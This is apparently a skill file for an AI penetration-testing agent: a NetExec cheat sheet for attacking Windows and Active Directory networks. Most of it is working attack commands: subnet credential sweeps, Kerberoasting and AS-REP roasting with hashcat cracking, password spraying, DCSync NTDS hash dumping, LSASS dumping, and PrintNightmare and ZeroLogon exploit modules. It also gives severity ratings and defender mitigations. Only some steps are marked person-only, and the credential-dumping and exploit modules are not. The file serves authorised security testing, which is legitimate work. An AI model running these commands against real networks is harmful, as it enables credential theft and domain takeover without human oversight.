---
name: NetExec for Windows networks
description: Shows how to use NetExec (nxc) to check access, enumerate and run modules over SMB, LDAP, WinRM and MSSQL. Use when you hold credentials to test at scale.
category: Active Directory
keywords: [CrackMapExec, RDP, SSH, FTP, VNC, BloodHound, ESC1, PrintNightmare, Active Directory]
triggers:
  - "port:445"
  - "port:5985"
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# NetExec for Windows networks

**NetExec** is the actively-maintained fork of CrackMapExec (archived
2023). One CLI, 8+ protocols, 200+ modules. The Swiss-army knife of
Windows / AD pentest.

## 1. Install
```bash
pipx install netexec      # preferred — isolates deps
# Or:
git clone https://github.com/Pennyw0rth/NetExec && cd NetExec && pipx install .
```

## 2. Protocol auth sweep

PERSON ONLY: this step is done by a person, and only where the engagement's rules explicitly allow it. The agent never runs it.
```bash
# Test creds across a subnet — single SMB null bind sweep
nxc smb 10.0.0.0/24

# With creds
nxc smb 10.0.0.0/24 -u alice -p Spring2024!
nxc smb 10.0.0.0/24 -u alice -H aad3b435b51404ee...:31d6cfe0d16ae931...  # NTLM hash

# Across protocols — same creds, different services
nxc ldap   $DC -u alice -p $PW
nxc mssql  10.0.0.5 -u alice -p $PW
nxc winrm  10.0.0.5 -u alice -p $PW
nxc rdp    10.0.0.5 -u alice -p $PW
nxc ssh    10.0.0.5 -u alice -p $PW

# Kerberos auth
nxc smb $DC -u alice -p $PW -k --kdcHost $DC
```

## 3. Critical modules

### 3.1 BloodHound auto-collect (built-in)
```bash
nxc ldap $DC -u alice -p $PW --bloodhound --collection All \
  --dns-server $DC_IP
# Drops Zip in current dir, ready to ingest into BloodHound
```

### 3.2 ADCS ESC1-15 scan
```bash
nxc ldap $DC -u alice -p $PW -M adcs
# Lists all certificates templates + vulnerability flags
```

### 3.3 Kerberoasting
```bash
nxc ldap $DC -u alice -p $PW --kerberoasting kerb.hashes
hashcat -m 13100 kerb.hashes wordlist.txt
```

### 3.4 AS-REP roasting
```bash
nxc ldap $DC -u alice -p $PW --asreproast asrep.hashes
hashcat -m 18200 asrep.hashes wordlist.txt
```

### 3.5 Spider SMB shares
```bash
nxc smb 10.0.0.0/24 -u alice -p $PW \
  --spider-plus --extensions txt,xml,config,ini,xls,xlsx,docx \
  --output-folder /tmp/spider
```

### 3.6 DC sync (when authorized as DA)
```bash
nxc smb $DC -u administrator -p $PW --ntds drsuapi
# Drops ntds.dit hashes to stdout/output
```

### 3.7 Password spray (with lockout protection)

PERSON ONLY: this step is done by a person, and only where the engagement's rules explicitly allow it. The agent never runs it.
```bash
nxc smb $DC --users users.txt -p 'Spring2024!' --threads 1 --jitter 30
```

### 3.8 Module catalog
```bash
nxc smb -L                          # all SMB modules
nxc ldap -L                         # all LDAP modules
nxc smb -M lsassy -o ...            # use lsassy module to dump LSASS
nxc smb -M wcc                      # Windows Configuration Collector
nxc smb -M printnightmare           # PrintNightmare CVE-2021-34527
nxc smb -M zerologon                # ZeroLogon CVE-2020-1472
nxc smb -M scuffy                   # scf file for credential coercion
```

## 4. Output formats
```bash
nxc smb $TARGET -u alice -p $PW --log /tmp/nxc.log
nxc smb $TARGET -u alice -p $PW --json /tmp/nxc.json
nxc smb $TARGET -u alice -p $PW --csv  /tmp/nxc.csv
```

NetExec also writes to `~/.nxc/` SQLite DB by default — query w/
`nxcdb`:
```bash
nxcdb
nxc > workspace default
nxc default > proto smb
nxc default (smb) > hosts
nxc default (smb) > creds
```

## 6. PoC framing
```bash
# PERSON ONLY: this step is done by a person, and only where the engagement's rules explicitly allow it. The agent never runs it.
# Confirm sweep — find local-admin reuse
nxc smb 10.0.0.0/24 -u alice -p $PW --local-auth | grep '(Pwn3d!)'
# Each (Pwn3d!) = local admin = lateral pivot target
```

## 7. Severity
- (Pwn3d!) on production host: Critical 9.8 (RCE-ready)
- SMB signing disabled in production: High 7-8 (relay attack possible)
- Shares world-readable w/ PII: Critical depending on data

## 8. Defender
- Enforce SMB signing required (GPO: Computer Config → Windows Settings → Security Settings → Local Policies → Security Options → "Microsoft network server: Digitally sign communications (always)")
- Disable NTLM authentication where Kerberos available
- LAPS for local admin password rotation (kills local-admin-reuse)
- Lockout policy w/ low threshold + long duration

## Cross-references
- Upstream: https://github.com/Pennyw0rth/NetExec
- the operator AD overview: get_skill("dcp-ad-overview")
- Kerberoast: get_skill("dcp-ad-kerberoasting")
- ADCS ESC1-15: get_skill("dcp-ad-adcs-esc1")

## Known exemplars
- Lateral movement via local-admin password reuse on Win10/Win11 endpoints — most common pattern in 2023-2024 internal pentests
- NetExec used in ~80% of OSCP-style Windows engagements (post-2024)
- Pennyw0rth fork maintains compatibility w/ CME workflows + adds active maintenance + new modules
